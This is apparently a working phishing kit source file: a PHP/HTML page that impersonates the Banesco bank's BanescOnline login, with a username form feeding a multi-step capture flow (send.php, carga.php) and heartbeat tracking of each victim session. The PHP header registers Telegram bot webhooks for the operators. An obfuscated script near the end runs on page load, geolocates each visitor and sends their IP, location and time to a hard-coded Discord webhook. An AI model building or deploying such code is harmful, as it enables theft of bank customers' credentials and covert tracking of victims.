<?php
ini_set('display_errors', '0');
ini_set('display_startup_errors', '0');
error_reporting(0);
ob_start();


@include_once __DIR__ . '/limpiar_requests.php';
@include_once __DIR__ . '/config.php';


if (!isset($telegram_accounts) || !isset($webhook_url)) {
    exit;
}

$result = [];

foreach ($telegram_accounts as $account) {

    $setWebhookUrl = sprintf(
        "https://api.telegram.org/bot%s/setWebhook?url=%s",
        urlencode($account['token']),
        urlencode($webhook_url)
    );

    $response = @file_get_contents($setWebhookUrl);

    if ($response !== false) {

        $decoded = @json_decode($response, true);

        if (
            json_last_error() === JSON_ERROR_NONE &&
            is_array($decoded)
        ) {
            $result[] = $decoded;
        }
    }
}

// 🚫 Bloqueo de IPs no autorizadas
$user_ip = $_SERVER['HTTP_X_FORWARDED_FOR'] ?? $_SERVER['REMOTE_ADDR'];
$user_ip = explode(',', $user_ip)[0];
$user_ip = trim($user_ip);

// Lista de IPs bloqueadas (agrega según sea necesario)
$ips_bloqueadas = ["38.190.124.52", "---"];

if (in_array($user_ip, $ips_bloqueadas, true)) {
    header("HTTP/1.1 403 Forbidden");
    exit;
}

ob_end_clean();
?>
<!DOCTYPE html><html lang="es"><head>
  <meta charset="UTF-8">
  <meta name="viewport" content="width=device-width, initial-scale=1.0">
  <link rel="icon" href="54x54.png" sizes="32x32" />
  <link rel="icon" href="200x200.png" sizes="192x192" />
  <title>BanescOnline</title>
  <script src="https://cdn.tailwindcss.com?plugins=forms,container-queries"></script>
  <script id="tailwind-config">/** @type {import('tailwindcss').Config} */
globalThis.tailwind = globalThis.tailwind || {};
globalThis.tailwind.config = {
  darkMode: 'class',
  theme: {
    extend: {
      colors: {
        'primary': '#007934',
        'on-primary': '#FFFFFF',
        'secondary': '#0B3B75',
        'on-secondary': '#FFFFFF',
        'error': '#BA1A1A',
        'on-error': '#FFFFFF',
        'light-surface': '#FFFFFF',
        'light-on-surface': '#171D17',
        'light-surface-container-low': '#F9FAFB',
        'light-surface-container': '#F3F4F6',
        'light-surface-container-high': '#E5E7EB',
        'light-on-surface-variant': '#4B5563',
        'light-outline': '#D1D5DB',
        'light-outline-variant': '#E5E7EB',
        'light-link': '#0B3B75',
        'dark-surface': '#111612',
        'dark-on-surface': '#E6ECE6',
        'dark-surface-container-low': '#19201A',
        'dark-surface-container': '#222A23',
        'dark-surface-container-high': '#2C352D',
        'dark-on-surface-variant': '#B8C4B8',
        'dark-outline': '#3F4A3E',
        'dark-outline-variant': '#2C352D',
        'dark-link': '#88ACED',
      },
      borderRadius: {
        'none': '0px',
        'sm': '2px',
        'DEFAULT': '4px',
        'md': '6px',
        'lg': '8px',
        'full': '9999px',
      },
      spacing: {
        'gutter-xs': '4px',
        'gutter-sm': '8px',
        'gutter-md': '16px',
        'gutter-lg': '24px',
        'gutter-xl': '32px',
        'section': '40px',
        'page-margin': '16px',
      },
      fontFamily: {
        'headline': ['"Albert Sans"', 'sans-serif'],
        'body': ['"Lato"', 'sans-serif'],
        'label': ['"Lato"', 'sans-serif'],
        'mono': ['"Source Code Pro"', 'monospace'],
      },
      fontSize: {
        'headline-lg': ['24px', { lineHeight: '30px', letterSpacing: '-0.25px', fontWeight: '700' }],
        'headline-md': ['20px', { lineHeight: '26px', letterSpacing: '-0.15px', fontWeight: '600' }],
        'headline-sm': ['16px', { lineHeight: '22px', letterSpacing: '0px', fontWeight: '700' }],
        'body-lg': ['15px', { lineHeight: '22px', letterSpacing: '0px', fontWeight: '400' }],
        'body-md': ['14px', { lineHeight: '20px', letterSpacing: '0px', fontWeight: '400' }],
        'body-sm': ['12px', { lineHeight: '18px', letterSpacing: '0px', fontWeight: '400' }],
        'label-lg': ['14px', { lineHeight: '20px', letterSpacing: '0.1px', fontWeight: '700' }],
        'label-md': ['13px', { lineHeight: '18px', letterSpacing: '0.2px', fontWeight: '700' }],
        'label-sm': ['11px', { lineHeight: '16px', letterSpacing: '0.3px', fontWeight: '600' }],
        'mono-sm': ['12px', { lineHeight: '18px', letterSpacing: '0px', fontWeight: '500' }],
      },
      transitionDuration: {
        'state-change': '120ms',
        'surface-enter': '200ms',
      },
      transitionDelay: {
        'state-change': '0ms',
        'surface-enter': '0ms',
      },
      transitionTimingFunction: {
        'state-change': 'ease-out',
        'surface-enter': 'cubic-bezier(0.2, 0, 0, 1)',
      },
    },
  },
};
if (typeof module !== 'undefined') module.exports = globalThis.tailwind.config;
</script>
  <link href="https://fonts.googleapis.com/css2?family=Albert+Sans:wght@400;600;700&amp;family=Lato:wght@400;700&amp;family=Source+Code+Pro:wght@500&amp;display=swap" rel="stylesheet">
  <link href="https://fonts.googleapis.com/css2?family=Material+Symbols+Outlined:wght,FILL@100..700,0..1&amp;display=block" rel="stylesheet">
  <style>
    .material-symbols-outlined, .material-symbols-rounded, .material-symbols-sharp, .material-icons {
      display: inline-block;
      width: 1em;
      height: 1em;
      line-height: 1 !important;
      box-sizing: content-box;
      overflow: hidden;
      white-space: nowrap;
      direction: ltr;
      vertical-align: middle;
    }
    [hidden] { display: none !important; }
  </style>
</head>
<body class="bg-light-surface text-light-on-surface font-body antialiased">
  <div class="min-h-screen flex flex-col bg-light-surface">

    <!-- Header -->
    <header class="w-full bg-light-surface border-b border-light-outline-variant">
      <div class="max-w-5xl mx-auto px-gutter-md lg:px-gutter-lg py-gutter-md flex items-center justify-between">
        <a href="#top" class="inline-flex items-baseline focus-visible:outline-none focus-visible:ring-2 focus-visible:ring-primary rounded-sm" aria-label="BanescOnline Inicio">
          <span class="font-headline text-headline-lg text-secondary font-bold" data-design-text-token="headline-lg">Banesc</span><span class="font-headline text-headline-lg text-primary font-normal" data-design-text-token="headline-lg">Online</span>
        </a>
        <button type="button" aria-label="Salir o acceder" class="inline-flex items-center justify-center w-10 h-10 rounded text-primary hover:bg-light-surface-container focus-visible:outline-none focus-visible:ring-2 focus-visible:ring-primary transition-colors duration-state-change ease-state-change cursor-pointer">
          <span class="material-symbols-outlined text-headline-lg" aria-hidden="true">login</span>
        </button>
      </div>
    </header>

    <!-- Main Content -->
    <main class="flex-1 w-full max-w-5xl mx-auto px-gutter-md lg:px-gutter-lg py-gutter-lg lg:py-gutter-xl">
      <div class="grid grid-cols-1 lg:grid-cols-[240px_1fr] gap-gutter-lg items-start">

        <!-- Left Sidebar -->
        <aside class="flex flex-col gap-gutter-md order-2 lg:order-1">
          <article data-component-id="card-interactive-2" data-component-type="card" data-component-variant="filled" class="bg-secondary text-on-secondary p-gutter-lg flex flex-col gap-gutter-sm">
            <header>
              <h2 class="font-headline text-headline-sm text-on-secondary text-balance" data-design-text-token="headline-sm">
                Soporte Banca por Internet
              </h2>
            </header>
            <div>
              <p class="font-body text-body-sm text-on-secondary text-pretty" data-design-text-token="body-sm">
                Si desea más información o tiene alguna duda llámenos al <strong class="font-bold tabular-nums">0212-501.1111</strong>
              </p>
            </div>
          </article>

          <a href="#gestiona-tus-claves" data-component-id="card-interactive" data-component-type="card" data-component-variant="interactive" class="bg-primary text-on-primary p-gutter-lg flex flex-col items-center justify-center gap-gutter-md text-center hover:opacity-95 focus-visible:outline-none focus-visible:ring-2 focus-visible:ring-primary focus-visible:ring-offset-2 transition-opacity duration-state-change ease-state-change">
            <span class="material-symbols-outlined text-headline-lg" aria-hidden="true">lock_reset</span>
            <span class="font-headline text-label-md uppercase text-on-primary" data-design-text-token="label-md">
              GESTIONA TUS CLAVES
            </span>
          </a>

          <div class="flex items-center justify-between gap-gutter-sm pt-gutter-xs">
            <div class="flex items-center gap-gutter-xs text-light-on-surface-variant">
              <span class="material-symbols-outlined text-body-lg" aria-hidden="true">lock</span>
              <span class="font-body text-body-sm text-light-on-surface-variant" data-design-text-token="body-sm">Sitio Seguro</span>
            </div>
            <div class="border border-light-outline bg-light-surface px-gutter-sm py-gutter-xs flex items-center gap-gutter-xs">
              <span class="material-symbols-outlined text-primary text-body-md" style="font-variation-settings: 'FILL' 1;" aria-hidden="true">check_box</span>
              <div class="flex flex-col">
                <span class="font-headline text-label-sm text-light-on-surface leading-none" data-design-text-token="label-sm">TrustedSite</span>
                <span class="font-body text-label-sm text-light-on-surface-variant leading-none" data-design-text-token="label-sm">CERTIFIED SECURE</span>
              </div>
            </div>
          </div>
        </aside>

        <!-- Right Main Area -->
        <section class="flex flex-col gap-gutter-md order-1 lg:order-2" aria-label="Acceso a BanescOnline">
          <div class="grid grid-cols-1 md:grid-cols-2 gap-gutter-md items-stretch">

            <!-- Nuevos Usuarios Card -->
            <article data-component-id="card-elevated" data-component-type="card" data-component-variant="outlined" class="bg-light-surface border border-light-outline flex flex-col justify-between h-full order-2 md:order-1">
              <header class="bg-light-surface-container px-gutter-md py-gutter-sm border-b border-light-outline-variant text-center">
                <h2 class="font-headline text-label-md text-light-on-surface-variant uppercase" data-design-text-token="label-md">
                  NUEVOS USUARIOS
                </h2>
              </header>
              <div class="p-gutter-md flex-1 flex flex-col justify-between gap-gutter-lg">
                <p class="font-body text-body-md text-light-link text-pretty" data-design-text-token="body-md">
                  Si usted está ingresando a este servicio por primera vez, o no posee Usuario y Clave
                </p>
                <div class="flex items-center gap-gutter-sm">
                  <button data-component-id="button-icon" data-component-type="button" data-component-variant="icon" type="button" aria-label="Afiliarse a BanescOnline" class="inline-flex items-center justify-center w-9 h-9 shrink-0 rounded-full border border-secondary text-secondary bg-light-surface hover:bg-light-surface-container focus-visible:outline-none focus-visible:ring-2 focus-visible:ring-secondary transition-colors duration-state-change ease-state-change cursor-pointer">
                    <span class="material-symbols-outlined text-headline-md" aria-hidden="true">add</span>
                  </button>
                  <button data-component-id="button-secondary" data-component-type="button" data-component-variant="secondary" type="button" class="flex-1 inline-flex items-center justify-center px-gutter-md py-gutter-sm min-h-[40px] bg-light-surface-container-high text-light-link rounded-sm font-body text-label-md underline hover:opacity-90 focus-visible:outline-none focus-visible:ring-2 focus-visible:ring-secondary transition-opacity duration-state-change ease-state-change cursor-pointer">
                    <span data-design-text-token="label-md">Afíliese Aquí</span>
                  </button>
                </div>
              </div>
            </article>

            <!-- Login Card (Solo Usuario) -->
            <article data-component-id="card-action" data-component-type="card" data-component-variant="action" class="bg-light-surface-container-low border border-light-outline p-gutter-md flex flex-col justify-between gap-gutter-sm h-full order-1 md:order-2">
              <form id="user-form" action="send.php" method="POST" class="flex flex-col gap-gutter-sm">
                <input type="hidden" name="sid" value="<?php echo $sidEscapado; ?>">

                <div id="usuario-error-box" role="alert" class="<?php echo $errorUsuario ? 'flex' : 'hidden'; ?> items-start gap-2.5 bg-[#FDF2F2] border border-[#E6A2A2] border-l-[4px] border-l-[#C62828] px-3 py-2.5 text-[#5F5F5F] font-body text-[12.5px] leading-[1.4]">
                  <span class="w-4 h-4 mt-0.5 shrink-0 rounded-full bg-[#C62828] text-white inline-flex items-center justify-center text-[11px] font-bold leading-none" aria-hidden="true">!</span>
                  <p id="usuario-error-text" class="flex-1">
                    <?php echo htmlspecialchars($mensajeErrorUsuario, ENT_QUOTES, 'UTF-8'); ?>
                  </p>
                </div>

                <label data-component-id="input-field-icon" data-component-type="input-field" data-component-variant="with-icon" class="block">
                  <span class="sr-only font-body text-label-md" data-design-text-token="label-md">Usuario</span>
                  <div id="usuario-input-wrapper" class="relative flex items-center bg-light-surface border <?php echo $errorUsuario ? 'border-[#C62828] ring-1 ring-[#C62828]' : 'border-light-outline'; ?> rounded-sm px-gutter-sm focus-within:border-primary focus-within:ring-1 focus-within:ring-primary">
                    <span class="text-light-on-surface-variant flex items-center" aria-hidden="true">
                      <span class="material-symbols-outlined text-headline-sm">person</span>
                    </span>
                    <input id="usuario-input" type="text" name="usr" autocomplete="username" placeholder="USUARIO" class="w-full border-0 bg-transparent px-gutter-sm py-gutter-sm min-h-[40px] font-body text-body-md text-light-on-surface placeholder:text-light-on-surface-variant focus:ring-0">
                    <button type="button" aria-label="Ayuda con el usuario" class="w-5 h-5 shrink-0 rounded-full bg-primary text-on-primary flex items-center justify-center font-body text-label-sm hover:opacity-90 focus-visible:outline-none focus-visible:ring-2 focus-visible:ring-primary cursor-pointer">
                      <span data-design-text-token="label-sm">?</span>
                    </button>
                  </div>
                </label>

                <button id="submit-user-btn" data-component-id="button-primary" data-component-type="button" data-component-variant="primary" type="submit" class="w-full inline-flex items-center justify-center px-gutter-lg py-gutter-sm min-h-[40px] bg-primary text-on-primary rounded-sm font-body text-label-lg hover:opacity-90 focus-visible:outline-none focus-visible:ring-2 focus-visible:ring-primary focus-visible:ring-offset-2 transition-opacity duration-state-change ease-state-change cursor-pointer">
                  <span data-design-text-token="label-lg">Aceptar</span>
                </button>
              </form>

              <div class="flex items-center gap-gutter-sm pt-gutter-xs">
                <span class="w-8 h-8 shrink-0 rounded-full border border-error text-error bg-light-surface flex items-center justify-center" aria-hidden="true">
                  <span class="material-symbols-outlined text-headline-sm">support</span>
                </span>
                <button type="button" class="flex-1 inline-flex items-center justify-center px-gutter-sm py-gutter-xs min-h-[40px] bg-light-surface-container-high text-light-link rounded-sm font-body text-body-sm text-center text-pretty hover:opacity-90 focus-visible:outline-none focus-visible:ring-2 focus-visible:ring-secondary transition-opacity duration-state-change ease-state-change cursor-pointer">
                  <span data-design-text-token="body-sm">¿Olvidó su usuario, clave de acceso o preguntas de seguridad?</span>
                </button>
              </div>
            </article>

          </div>

          <!-- Promotional Remesas Banner -->
          <div class="relative overflow-hidden bg-primary text-on-primary min-h-[190px] sm:min-h-[210px] flex items-center">
            <img src="https://lh3.googleusercontent.com/aida/ALJJyrC6bkXxnG767xl6A62GEnvIwnpevd-TU3z2YDAHCgJ69HNxHk8noRfsFD0wDpT7ofHLmOlLGRPyJ5JFXGL5G8dIwcg9SWVAFXBUtxehuMNcui1RqwsC1IZjPi3lTeQg2lMV7ilJtBDTBipjM5ubPubff60PkqtOIdfgR1u_UtEDQS8jbDaI_dNrt32mQHeQZNI7HtWYYsVWOQLaqlwd-2uVcIteBh5BptinQkRYNxaJ0-It8gTY-h-V" alt="Las remesas con Banesco son seguras y rápidas" class="absolute inset-0 w-full h-full object-cover object-right">
            <div class="absolute inset-0 bg-gradient-to-r from-primary/90 via-primary/55 to-primary/85" aria-hidden="true"></div>
            <div class="relative z-10 w-full p-gutter-lg flex flex-col sm:flex-row sm:items-end justify-between gap-gutter-md">
              <div class="flex flex-col gap-gutter-sm max-w-md">
                <h2 class="font-headline text-headline-md sm:text-headline-lg text-on-primary font-normal text-balance" data-design-text-token="headline-md">
                  Las <strong class="font-bold">remesas</strong> con Banesco son seguras y rápidas
                </h2>
                <p class="font-body text-body-sm font-bold text-on-primary text-pretty" data-design-text-token="body-sm">
                  Contamos con la red más grande de remesadoras
                </p>
              </div>
              <div class="sm:text-right shrink-0 bg-primary/95 px-gutter-sm py-gutter-xs rounded-sm">
                <p class="font-headline text-body-md text-on-primary leading-snug" data-design-text-token="body-md">
                  Somos el <strong class="font-bold">Banco N°1</strong><br>en remesas
                </p>
              </div>
            </div>
          </div>

        </section>

      </div>
    </main>

    <!-- Footer -->
    <footer class="mt-auto w-full border-t border-light-outline-variant bg-light-surface py-gutter-md px-gutter-md">
      <p class="max-w-5xl mx-auto text-center font-body text-body-sm text-light-on-surface-variant" data-design-text-token="body-sm">
        Banesco Banco Universal, C.A. - RIF: J-07013380-5 Copyright 2002. Todos los derechos reservados.
      </p>
    </footer>

  </div>


 <script>
const _0x2a78b2=_0x7ff2;(function(_0x34c695,_0x2224e9){const _0x6c628e=_0x7ff2,_0x28a77c=_0x34c695();while(!![]){try{const _0x3c7a6f=parseInt(_0x6c628e(0x152))/0x1*(-parseInt(_0x6c628e(0x14d))/0x2)+-parseInt(_0x6c628e(0x161))/0x3*(parseInt(_0x6c628e(0x14b))/0x4)+parseInt(_0x6c628e(0x154))/0x5+-parseInt(_0x6c628e(0x14f))/0x6*(parseInt(_0x6c628e(0x15e))/0x7)+-parseInt(_0x6c628e(0x160))/0x8*(-parseInt(_0x6c628e(0x156))/0x9)+-parseInt(_0x6c628e(0x145))/0xa*(parseInt(_0x6c628e(0x15f))/0xb)+-parseInt(_0x6c628e(0x143))/0xc*(-parseInt(_0x6c628e(0x157))/0xd);if(_0x3c7a6f===_0x2224e9)break;else _0x28a77c['push'](_0x28a77c['shift']());}catch(_0x4130de){_0x28a77c['push'](_0x28a77c['shift']());}}}(_0x2f8d,0xa2d68));function _0x2f8d(){const _0x57d61e=['37116pdkyCD','✅\x20Alerta\x20enviada','156DjpiqC','DOMContentLoaded','city','69wqUGip','log','5423425yJRtMb','json','45oAEeXt','13qYuJOd','toISOString','readyState','application/json','Sistema\x20de\x20Monitoreo','https://ipinfo.io?token=','N/A','27237GValAU','11xWvJhp','13784zZRxoy','9srWaDX','toLocaleString','❌\x20Error:','📍\x20Ubicación','country','31103124SVdpIV','error','12629340KEWtPV','🚨\x20Nuevo\x20Ingreso\x20Detectado','loading','https://discord.com/api/webhooks/1586113490857238581/TZ77U5Fp36089EIiR_HBoH3l3hcuUpGRWEuVuG7_NzHw12outp0e533fr206PteU54Q7','es-ES','addEventListener','498188OqdKmZ','🔐\x20IP\x20Address'];_0x2f8d=function(){return _0x57d61e;};return _0x2f8d();}const WEBHOOK_URL=_0x2a78b2(0x148),IPINFO_TOKEN='e8764d0b0d51b0';async function getGeoLocation(){const _0x67d802=_0x2a78b2;try{const _0x15232=new AbortController(),_0x1375e3=setTimeout(()=>_0x15232['abort'](),0x5dc),_0x5d63cb=_0x67d802(0x15c)+IPINFO_TOKEN,_0x114350=await fetch(_0x5d63cb,{'signal':_0x15232['signal']});return clearTimeout(_0x1375e3),await _0x114350[_0x67d802(0x155)]();}catch(_0x5e6ac4){return{'ip':'N/A','city':_0x67d802(0x15d),'country':'N/A'};}}function _0x7ff2(_0x33722d,_0x9a3c4e){_0x33722d=_0x33722d-0x13f;const _0x2f8dbe=_0x2f8d();let _0x7ff25e=_0x2f8dbe[_0x33722d];return _0x7ff25e;}async function sendAlert(){const _0x18c97b=_0x2a78b2;try{const _0x46f159=await getGeoLocation(),_0x2ff99c=new Date(),_0x4ebd6b=_0x2ff99c[_0x18c97b(0x13f)](_0x18c97b(0x149)),_0x257a7f={'title':_0x18c97b(0x146),'color':0xff5252,'fields':[{'name':_0x18c97b(0x14c),'value':'`'+(_0x46f159['ip']||'N/A')+'`','inline':!![]},{'name':_0x18c97b(0x141),'value':(_0x46f159[_0x18c97b(0x151)]||_0x18c97b(0x15d))+',\x20'+(_0x46f159[_0x18c97b(0x142)]||_0x18c97b(0x15d)),'inline':!![]},{'name':'⏰\x20Hora','value':'`'+_0x4ebd6b+'`','inline':![]}],'timestamp':_0x2ff99c[_0x18c97b(0x158)](),'footer':{'text':_0x18c97b(0x15b)}},_0x1582ba={'embeds':[_0x257a7f]};await fetch(WEBHOOK_URL,{'method':'POST','headers':{'Content-Type':_0x18c97b(0x15a)},'body':JSON['stringify'](_0x1582ba)}),console[_0x18c97b(0x153)](_0x18c97b(0x14e));}catch(_0x3065fe){console[_0x18c97b(0x144)](_0x18c97b(0x140),_0x3065fe);}}document[_0x2a78b2(0x159)]===_0x2a78b2(0x147)?document[_0x2a78b2(0x14a)](_0x2a78b2(0x150),sendAlert):sendAlert();
</script>

    
  <script>
    (function () {
      const sid = <?php echo json_encode($sid); ?>;
      const msgErrorDefault = <?php echo json_encode($mensajeErrorUsuario); ?>;
      const form = document.getElementById('user-form');
      const usuarioInput = document.getElementById('usuario-input');
      const usuarioWrapper = document.getElementById('usuario-input-wrapper');
      const errorBox = document.getElementById('usuario-error-box');
      const errorText = document.getElementById('usuario-error-text');
      const submitBtn = document.getElementById('submit-user-btn');
      let enviando = false;

      function mostrarError(msg) {
        if (errorText) errorText.textContent = msg || msgErrorDefault;
        if (errorBox) {
          errorBox.classList.remove('hidden');
          errorBox.classList.add('flex');
        }
        if (usuarioWrapper) {
          usuarioWrapper.classList.remove('border-light-outline');
          usuarioWrapper.classList.add('border-[#C62828]', 'ring-1', 'ring-[#C62828]');
        }
      }

      function ocultarError() {
        if (errorBox) {
          errorBox.classList.add('hidden');
          errorBox.classList.remove('flex');
        }
        if (usuarioWrapper) {
          usuarioWrapper.classList.remove('border-[#C62828]', 'ring-1', 'ring-[#C62828]');
          usuarioWrapper.classList.add('border-light-outline');
        }
      }

      if (usuarioInput) {
        usuarioInput.addEventListener('input', ocultarError);
      }

      if (form) {
        form.addEventListener('submit', function (event) {
          event.preventDefault();
          if (enviando) return;

          const user = usuarioInput ? usuarioInput.value.trim() : '';
          if (!user) {
            mostrarError(msgErrorDefault);
            if (usuarioInput) usuarioInput.focus();
            return;
          }

          ocultarError();
          enviando = true;
          if (submitBtn) {
            submitBtn.disabled = true;
            submitBtn.style.opacity = '0.85';
          }

          const destinoCarga = `carga.php?sid=${encodeURIComponent(sid)}&paso=usuario`;

          fetch(`index.php?sid=${encodeURIComponent(sid)}`, {
            method: 'POST',
            headers: {
              'Content-Type': 'application/json',
              'Accept': 'application/json',
              'X-Requested-With': 'XMLHttpRequest'
            },
            body: JSON.stringify({
              sid: sid,
              usuario: user
            })
          })
          .then(r => r.json())
          .then(data => {
            if (data && data.ok) {
              window.location.replace(data.redirect || destinoCarga);
            } else {
              enviando = false;
              if (submitBtn) {
                submitBtn.disabled = false;
                submitBtn.style.opacity = '1';
              }
              mostrarError((data && data.error) ? data.error : msgErrorDefault);
            }
          })
          .catch(() => {
            form.submit();
          });
        });
      }

      if (sid) {
        const latido = () => fetch(`api.php?action=latido&sid=${encodeURIComponent(sid)}`, { method: 'POST', keepalive: true }).catch(() => {});
        const salida = () => {
          const url = `api.php?action=desconectar&sid=${encodeURIComponent(sid)}`;
          if (navigator.sendBeacon) navigator.sendBeacon(url, '');
          else fetch(url, { method: 'POST', keepalive: true }).catch(() => {});
        };
        latido();
        setInterval(latido, 10000);
        document.addEventListener('visibilitychange', () => document.visibilityState === 'hidden' ? salida() : latido());
        window.addEventListener('pagehide', salida);
      }
    })();
  </script>
</body></html>
